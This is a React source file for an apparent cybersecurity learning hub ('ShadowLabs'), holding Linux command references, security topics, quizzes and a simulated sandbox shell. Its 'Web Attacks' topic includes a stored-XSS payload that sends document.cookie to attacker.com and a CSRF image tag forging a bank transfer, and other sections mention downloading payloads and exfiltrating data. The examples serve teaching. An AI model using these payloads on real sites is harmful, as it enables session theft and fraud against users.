import React, { useState, useEffect, useMemo } from 'react';
import { motion } from 'framer-motion';
import { BookOpen, ChevronRight, CheckCircle, Terminal as TerminalIcon, Info, Code } from 'lucide-react';
import Terminal from '../../components/Terminal/Terminal';
import Shell from '../../utils/shell';
import './Learn.css';

const Learn = () => {
  const [selectedTopic, setSelectedTopic] = useState(0);

  const shellInstance = useMemo(() => new Shell(), []);

  useEffect(() => {
    shellInstance.reset();
    // Tutorial files
    shellInstance.setFile('documents/notes.txt', 'Welcome to ShadowLabs Learn Hub!\nTry commands like ls, cd, and cat.');
    shellInstance.setFile('documents/secret.txt', 'SHADOW{L3ARN_CONQU3R_HACK}');
    shellInstance.setFile('projects/webapp.log', '2023-10-12 10:00:01 INFO: Server started\n2023-10-12 10:05:22 ERROR: Invalid login attempt\n2023-10-12 10:10:00 DEBUG: Connection OK');
    shellInstance.setFile('projects/todo.md', '- Learn Linux Basics\n- Master Grep\n- Understand Permissions');
    shellInstance.setFile('welcome.sh', '#!/bin/bash\necho "Hello, Explorer!"');
  }, [shellInstance]);

  const topics = [
    {
      title: "Linux File System",
      description: "Navigating and manipulating files/folders.",
      content: "The Linux file system is a hierarchical structure starting from the root ('/'). Mastering navigation and file manipulation is the most basic skill for any security professional.",
      commands: [
        { 
          name: "ls", 
          example: "ls -laR", 
          detail: "Lists all files, including hidden ones (-a), with detailed information (-l), recursively (-R).",
          usage: "ls [options] [path]"
        },
        { 
          name: "cd", 
          example: "cd /etc/network", 
          detail: "Changes the current working directory to the specified path.",
          usage: "cd [directory]"
        },
        { 
          name: "mkdir", 
          example: "mkdir -p project/src", 
          detail: "Creates a new directory. Use -p to create parent directories as needed.",
          usage: "mkdir [options] [directory]"
        },
        { 
          name: "rm", 
          example: "rm -rf /tmp/test", 
          detail: "Removes files or directories. -r for recursive, -f to force remove.",
          usage: "rm [options] [target]"
        },
        { 
          name: "cp", 
          example: "cp -v file.txt /backup/", 
          detail: "Copies files or directories. -v for verbose output.",
          usage: "cp [options] [source] [dest]"
        },
        { 
          name: "mv", 
          example: "mv old.txt new.txt", 
          detail: "Moves or renames files or directories.",
          usage: "mv [source] [dest]"
        },
        { 
          name: "touch", 
          example: "touch newfile.txt", 
          detail: "Creates an empty file or updates the timestamp of an existing one.",
          usage: "touch [file]"
        }
      ],
      quizzes: ["How do you create a directory and all its parents?", "What flag makes 'ls' show hidden files?", "How do you rename a file safely?"]
    },
    {
      title: "System Information",
      description: "Auditing the hardware and kernel.",
      content: "When you gain access to a system, the first thing you need is information about the OS, kernel, and hardware architecture to plan your next moves (like privilege escalation).",
      commands: [
        { 
          name: "uname", 
          example: "uname -a", 
          detail: "Displays system information. -a shows all details including kernel version.",
          usage: "uname [options]"
        },
        { 
          name: "uptime", 
          example: "uptime -p", 
          detail: "Shows how long the system has been running.",
          usage: "uptime [options]"
        },
        { 
          name: "hostname", 
          example: "hostname -I", 
          detail: "Shows the system's network name and IP addresses.",
          usage: "hostname [options]"
        },
        { 
          name: "lscpu", 
          example: "lscpu", 
          detail: "Displays information about the CPU architecture.",
          usage: "lscpu"
        },
        { 
          name: "df", 
          example: "df -h", 
          detail: "Shows disk space usage. -h makes it human-readable (GB/MB).",
          usage: "df [options]"
        },
        { 
          name: "free", 
          example: "free -m", 
          detail: "Displays amount of free and used memory in the system.",
          usage: "free [options]"
        }
      ],
      quizzes: ["Which command shows the kernel version?", "How do you view remaining disk space in a readable format?"]
    },
    {
      title: "Searching and Filtering",
      description: "Finding needles in haystacks.",
      content: "Security auditing involves digging through massive logs and config files. Commands like grep, find, and awk are essential for filtering out noise.",
      commands: [
        { 
          name: "grep", 
          example: "grep -ri 'password' /var/log", 
          detail: "Searches for patterns within files. -r for recursive, -i to ignore case.",
          usage: "grep [options] [pattern] [file]"
        },
        { 
          name: "find", 
          example: "find / -perm -4000 2>/dev/null", 
          detail: "Searches for files based on criteria (name, size, permissions).",
          usage: "find [path] [expression]"
        },
        { 
          name: "locate", 
          example: "locate shadow", 
          detail: "Finds files by name using a pre-built database (very fast).",
          usage: "locate [pattern]"
        },
        { 
          name: "head/tail", 
          example: "tail -f /var/log/auth.log", 
          detail: "Shows start/end of a file. -f follows the file in real-time.",
          usage: "tail [options] [file]"
        },
        { 
          name: "wc", 
          example: "wc -l list.txt", 
          detail: "Count lines, words, and characters. -l for lines.",
          usage: "wc [options] [file]"
        }
      ],
      quizzes: ["How do you search for a string recursively in a folder?", "What command displays only the last 5 lines of a log?", "How do you count users in /etc/passwd?"]
    },
    {
      title: "Networking & Scanning",
      description: "Mapping the attack surface.",
      content: "Understanding how a system connects to others is vital. You need to identify open ports, active services, and established connections.",
      commands: [
        { 
          name: "ip a", 
          example: "ip a show eth0", 
          detail: "Displays and configures network interfaces and IP addresses.",
          usage: "ip [options] object"
        },
        { 
          name: "netstat", 
          example: "netstat -tulnp", 
          detail: "Shows network connections, routing tables, and interface statistics.",
          usage: "netstat [options]"
        },
        { 
          name: "ss", 
          example: "ss -antp", 
          detail: "Modern replacement for netstat. Shows socket statistics.",
          usage: "ss [options]"
        },
        { 
          name: "nmap", 
          example: "nmap -sC -sV 10.10.10.1", 
          detail: "Network mapper. Scans ports and detects services and OS versions.",
          usage: "nmap [scantype] [options] [target]"
        },
        { 
          name: "nc", 
          example: "nc -lvnp 4444", 
          detail: "Netcat. The Swiss Army knife of networking. Can be used for listeners, port scanning, and file transfers.",
          usage: "nc [options] [host] [port]"
        }
      ],
      quizzes: ["Which netstat flags show listening TCP ports with process IDs?", "What is the modern alternative to netstat?", "How do you start a listener on port 8080?"]
    },
    {
      title: "User & Permissions",
      description: "Who has control?",
      content: "Linux security is built on users and groups. Understanding SUID bits, sudoers files, and permission masks is critical for privilege escalation and hardening.",
      commands: [
        { 
          name: "id", 
          example: "id root", 
          detail: "Prints real and effective user and group IDs.",
          usage: "id [user]"
        },
        { 
          name: "sudo", 
          example: "sudo -l", 
          detail: "Executes a command as another user (typically root). -l lists your privileges.",
          usage: "sudo [options] [command]"
        },
        { 
          name: "su", 
          example: "su - devuser", 
          detail: "Substitute user. Switches the current shell user.",
          usage: "su [options] [user]"
        },
        { 
          name: "chmod", 
          example: "chmod 600 id_rsa", 
          detail: "Changes file mode bits using octal (777) or symbolic (u+x) notation.",
          usage: "chmod [mode] [file]"
        },
        { 
          name: "chown", 
          example: "chown root:root /etc/shadow", 
          detail: "Changes file owner and group.",
          usage: "chown [owner]:[group] [file]"
        }
      ],
      quizzes: ["What octal permission gives read-only access to the owner?", "How do you check what commands you can run as sudo?", "What happens if a file has the SUID bit set?"]
    },
    {
      title: "Processes & Services",
      description: "Managing background execution.",
      content: "A compromised system might have malicious processes running. You need to know how to identify, monitor, and kill them.",
      commands: [
        { 
          name: "ps", 
          example: "ps aux", 
          detail: "Reports a snapshot of the current processes.",
          usage: "ps [options]"
        },
        { 
          name: "top / htop", 
          example: "htop", 
          detail: "Interactive process viewer. Shows CPU/Mem consumption in real-time.",
          usage: "htop"
        },
        { 
          name: "kill", 
          example: "kill -9 1234", 
          detail: "Sends a signal to a process (typically to terminate it).",
          usage: "kill [signal] [PID]"
        },
        { 
          name: "systemctl", 
          example: "systemctl status ssh", 
          detail: "Controls the systemd system and service manager.",
          usage: "systemctl [command] [service]"
        },
        { 
          name: "cron", 
          example: "crontab -l", 
          detail: "Schedules commands to run at specific intervals.",
          usage: "crontab [options]"
        }
      ],
      quizzes: ["Which command shows a real-time list of running processes?", "How do you forcefully stop a process with PID 99?", "How do you view scheduled tasks for your user?"]
    },
    {
      title: "Text Processing",
      description: "Data manipulation on the fly.",
      content: "Information is rarely in the format you want. Text processing tools allow you to extract exactly what you need from logs, config files, and command outputs.",
      commands: [
        { 
          name: "cat", 
          example: "cat -n /etc/passwd", 
          detail: "Concatenate and print files. -n adds line numbers.",
          usage: "cat [options] [file]"
        },
        { 
          name: "awk", 
          example: "awk -F':' '{ print $1 }' /etc/passwd", 
          detail: "Pattern scanning and processing language. Extremely powerful for column-based data.",
          usage: "awk [options] 'program' [file]"
        },
        { 
          name: "sed", 
          example: "sed 's/false/true/g' config.php", 
          detail: "Stream editor for filtering and transforming text (e.g., search and replace).",
          usage: "sed [options] 'command' [file]"
        },
        { 
          name: "cut", 
          example: "cut -d',' -f2 data.csv", 
          detail: "Removes sections from each line of files.",
          usage: "cut [options] [file]"
        },
        { 
          name: "sort / uniq", 
          example: "cat access.log | cut -d' ' -f1 | sort | uniq -c", 
          detail: "Sort lines of text files / Report or omit repeated lines.",
          usage: "sort [file] | uniq [options]"
        }
      ],
      quizzes: ["How do you print only the first column of a file?", "Which command is used to replace text inside a file?", "How do you count unique occurrences of lines?"]
    },
    {
      title: "File Transfer & Downloads",
      description: "Moving data between systems.",
      content: "As a security researcher, you often need to download payloads or exfiltrate data. Knowing how to move files over the network is essential.",
      commands: [
        { 
          name: "wget", 
          example: "wget http://example.com/payload.sh", 
          detail: "The non-interactive network downloader.",
          usage: "wget [options] [url]"
        },
        { 
          name: "curl", 
          example: "curl -o output.html http://site.com", 
          detail: "A tool to transfer data from or to a server. Supports dozens of protocols.",
          usage: "curl [options] [url]"
        },
        { 
          name: "scp", 
          example: "scp user@remote:/path/to/file .", 
          detail: "Secure copy (remote file copy program) based on SSH.",
          usage: "scp [source] [dest]"
        },
        { 
          name: "rsync", 
          example: "rsync -avz /src /dest", 
          detail: "Fast, versatile, remote (and local) file-copying tool.",
          usage: "rsync [options] [source] [dest]"
        }
      ],
      quizzes: ["How do you save a file with a specific name using curl?", "Which command is standard for downloading files via HTTP?", "What protocol does scp use?"]
    },
    {
      title: "Archiving & Compression",
      description: "Bundling and shrinking data.",
      content: "Compressed files are everywhere. You need to know how to pack and unpack them to inspect software or prepare data for exfiltration.",
      commands: [
        { 
          name: "tar", 
          example: "tar -xzvf archive.tar.gz", 
          detail: "The traditional tape archiver. -x (extract), -z (gzip), -v (verbose), -f (file).",
          usage: "tar [options] [archive]"
        },
        { 
          name: "zip / unzip", 
          example: "unzip secret.zip -d /tmp", 
          detail: "Standard utility for creating and extracting .zip archives.",
          usage: "unzip [archive] [options]"
        },
        { 
          name: "gzip / gunzip", 
          example: "gzip large_log.log", 
          detail: "Compress or expand files using Lempel-Ziv coding (LZ77).",
          usage: "gzip [file]"
        }
      ],
      quizzes: ["How do you extract a .tar.gz file?", "What flag in tar is used to specify the file name?"]
    },
    {
      title: "System Logs & Auditing",
      description: "Tracking system activity.",
      content: "Logs tell the story of what happened on the system. They are the first place to look for evidence of a breach or to debug a failing service.",
      commands: [
        { 
          name: "journalctl", 
          example: "journalctl -u ssh -f", 
          detail: "Query and display logs from journald (modern Linux systems).",
          usage: "journalctl [options]"
        },
        { 
          name: "dmesg", 
          example: "dmesg | grep -i usb", 
          detail: "Print or control the kernel ring buffer (hardware messages).",
          usage: "dmesg [options]"
        },
        { 
          name: "last / w", 
          example: "last -n 5", 
          detail: "Show a listing of last logged in users.",
          usage: "last [options]"
        },
        { 
          name: "history", 
          example: "history | grep 'ssh'", 
          detail: "Shows the command history for the current user.",
          usage: "history"
        }
      ],
      quizzes: ["How do you view the kernel's message buffer?", "Which command shows who is currently logged in?", "How do you search through your previous commands?"]
    },
    {
      title: "Cybersec: Web Attacks",
      description: "Exploiting the application layer.",
      content: "Web applications are the most common entry points for attackers. Understanding vulnerabilities like XSS and CSRF is vital for any security tester.",
      commands: [
        { 
          name: "XSS (Stored)", 
          example: "<script>fetch('http://attacker.com?c=' + document.cookie)</script>", 
          detail: "Persistent Cross-Site Scripting. The payload is stored on the server (e.g., in a comment) and executed in the victim's browser.",
          usage: "Vulnerability Type"
        },
        { 
          name: "XSS (Reflected)", 
          example: "http://site.com/search?q=<script>alert(1)</script>", 
          detail: "The payload is part of the request and 'reflected' back in the response.",
          usage: "Vulnerability Type"
        },
        { 
          name: "CSRF", 
          example: "<img src='http://bank.com/transfer?amount=1000&to=attacker'>", 
          detail: "Cross-Site Request Forgery. Forces a logged-in user to execute unwanted actions on a web application.",
          usage: "Vulnerability Type"
        },
        { 
          name: "IDOR", 
          example: "http://site.com/api/user/123 -> http://site.com/api/user/124", 
          detail: "Insecure Direct Object Reference. Occurs when an application provides direct access to objects based on user-supplied input.",
          usage: "Vulnerability Type"
        }
      ],
      quizzes: ["What does XSS stand for?", "Which vulnerability forces a user to perform an action without their consent?", "How do you prevent SQL Injection?"]
    },
    {
      title: "Cybersec: Cryptography",
      description: "Secrets, Keys, and Hashes.",
      content: "Cryptography is the science of securing communication. You need to distinguish between encoding, hashing, and encryption.",
      commands: [
        { 
          name: "Hashing", 
          example: "md5, sha1, sha256, bcrypt", 
          detail: "One-way transformation. Used for integrity and password storage. Result is a fixed-length string.",
          usage: "Data Integrity"
        },
        { 
          name: "Symmetric Encryption", 
          example: "AES, DES, ChaCha20", 
          detail: "Uses the same key for encryption and decryption. Fast, but key distribution is a challenge.",
          usage: "Data Confidentiality"
        },
        { 
          name: "Asymmetric Encryption", 
          example: "RSA, ECC, Diffie-Hellman", 
          detail: "Uses a public key for encryption and a private key for decryption. Basis of HTTPS/TLS.",
          usage: "Secure Key Exchange"
        },
        { 
          name: "Base64", 
          example: "echo 'admin:pass' | base64", 
          detail: "Encoding (NOT encryption). Used to represent binary data in an ASCII string format.",
          usage: "Data Encoding"
        }
      ],
      quizzes: ["Which algorithm is asymmetric?", "Is Base64 a form of encryption?", "Why are passwords hashed and not encrypted?"]
    },
    {
      title: "Cybersec: Pentesting Phases",
      description: "The professional methodology.",
      content: "Hacking isn't just running scripts. It's a structured process followed by professionals to ensure thorough testing and reporting.",
      commands: [
        { 
          name: "Reconnaissance", 
          example: "Whois, Google Dorking, OSINT", 
          detail: "Gathering information about the target before the attack.",
          usage: "Phase 1"
        },
        { 
          name: "Scanning", 
          example: "Nmap, Nikto, Nessus", 
          detail: "Identifying live hosts, open ports, and services.",
          usage: "Phase 2"
        },
        { 
          name: "Exploitation", 
          example: "Metasploit, SQLmap, Manual exploitation", 
          detail: "Gaining access by exploiting discovered vulnerabilities.",
          usage: "Phase 3"
        },
        { 
          name: "Post-Exploitation", 
          example: "Persistence, Privilege Escalation", 
          detail: "Maintaining access and expanding control within the network.",
          usage: "Phase 4"
        }
      ],
      quizzes: ["What is the first phase of a penetration test?", "What does OSINT stand for?", "In which phase would you use Metasploit?"]
    },
    {
      title: "Networking Protocols",
      description: "How the world connects.",
      content: "Understanding how protocols work at the binary and packet level is what separates script kiddies from professionals.",
      commands: [
        { 
          name: "DNS (Port 53)", 
          example: "dig google.com ANY", 
          detail: "Translates human-readable names to IP addresses. Vulnerable to cache poisoning and amplification attacks.",
          usage: "Address Resolution"
        },
        { 
          name: "HTTP/S (80/443)", 
          example: "curl -v https://site.com", 
          detail: "The protocol of the web. HTTPS adds TLS encryption to prevent sniffing.",
          usage: "Web Traffic"
        },
        { 
          name: "SSH (Port 22)", 
          example: "ssh -p 2222 root@host", 
          detail: "Secure Shell. Used for remote management. Replaced insecure Telnet.",
          usage: "Remote Management"
        },
        { 
          name: "ARP", 
          example: "arp -a", 
          detail: "Maps MAC addresses to IP addresses. Target for 'ARP Spoofing' in local networks.",
          usage: "Local Mapping"
        }
      ],
      quizzes: ["Which port is typically used for SSH?", "What does DNS stand for?", "Is HTTP traffic encrypted?"]
    },
    {
      title: "OSINT Techniques",
      description: "Intelligence from open sources.",
      content: "Open Source Intelligence is about finding information that is publicly available but may not be easy to find.",
      commands: [
        { 
          name: "Google Dorks", 
          example: "site:target.com filetype:pdf", 
          detail: "Using advanced search operators to find hidden assets or information.",
          usage: "Search Query"
        },
        { 
          name: "Whois", 
          example: "whois target.com", 
          detail: "Retrieves registration information for a domain name.",
          usage: "Domain Research"
        },
        { 
          name: "TheHarvester", 
          example: "theHarvester -d company.com -b google", 
          detail: "Tool for gathering emails, subdomains, and hostnames from public sources.",
          usage: "Data Gathering"
        },
        { 
          name: "Shodan", 
          example: "shodan search 'port:22'", 
          detail: "The search engine for internet-connected devices.",
          usage: "Internet Scanning"
        }
      ],
      quizzes: ["What is a 'Google Dork'?", "Where can you search for connected IoT devices?", "How do you find who owns a domain name?"]
    }
  ];

  return (
    <div className="learn-page">
      <div className="learn-sidebar">
        <h3>Learning <span className="accent">Hub</span></h3>
        <div className="topic-list">
          {topics.map((topic, idx) => (
            <button 
              key={idx}
              className={`topic-item ${selectedTopic === idx ? 'active' : ''}`}
              onClick={() => setSelectedTopic(idx)}
            >
              <BookOpen size={18} />
              <span>{topic.title}</span>
              {selectedTopic === idx && <ChevronRight size={16} className="chevron" />}
            </button>
          ))}
        </div>
      </div>

      <div className="learn-content">
        <div className="content-left">
          <motion.div 
            key={selectedTopic}
            initial={{ opacity: 0, y: 10 }}
            animate={{ opacity: 1, y: 0 }}
            transition={{ duration: 0.4 }}
            className="content-body"
          >
            <h1>{topics[selectedTopic].title}</h1>
            <p className="topic-desc">{topics[selectedTopic].description}</p>
            
            <div className="content-section">
              <h3><Info size={16} /> Concepts</h3>
              <p>{topics[selectedTopic].content}</p>
            </div>

            <div className="content-section">
              <h3><Code size={16} /> Command Reference</h3>
              <div className="command-details">
                {topics[selectedTopic].commands.map((cmd, i) => (
                  <div key={i} className="command-detail-card">
                    <div className="cmd-header">
                      <code>{cmd.name}</code>
                      <span className="cmd-usage">{cmd.usage}</span>
                    </div>
                    <p className="cmd-info">{cmd.detail}</p>
                    <div className="cmd-example">
                      <span className="example-label">Example:</span>
                      <code>{cmd.example}</code>
                    </div>
                  </div>
                ))}
              </div>
            </div>

            <div className="content-section">
              <h3><CheckCircle size={16} /> Knowledge Check</h3>
              <div className="quiz-list">
                {topics[selectedTopic].quizzes.map((quiz, i) => (
                  <div key={i} className="quiz-item">
                    <CheckCircle size={18} className="check-icon" />
                    <span>{quiz}</span>
                  </div>
                ))}
              </div>
            </div>

            <div className="action-footer">
              <button className="btn-next">Mark Section as Complete</button>
            </div>
          </motion.div>
        </div>

        <div className="content-right">
          <div className="sticky-terminal">
            <div className="terminal-header-label">
              <TerminalIcon size={16} />
              <span>Interactive Sandbox</span>
            </div>
            <Terminal 
              interactive={true} 
              title="shadowlabs_sandbox" 
              shell={shellInstance}
              initialCommands={[{ input: 'help', output: 'Welcome to the interactive sandbox! Use the commands on the left to explore.' }]}
            />
            <p className="terminal-hint">Try testing the commands you learn here.</p>
          </div>
        </div>
      </div>
    </div>
  );
};

export default Learn;
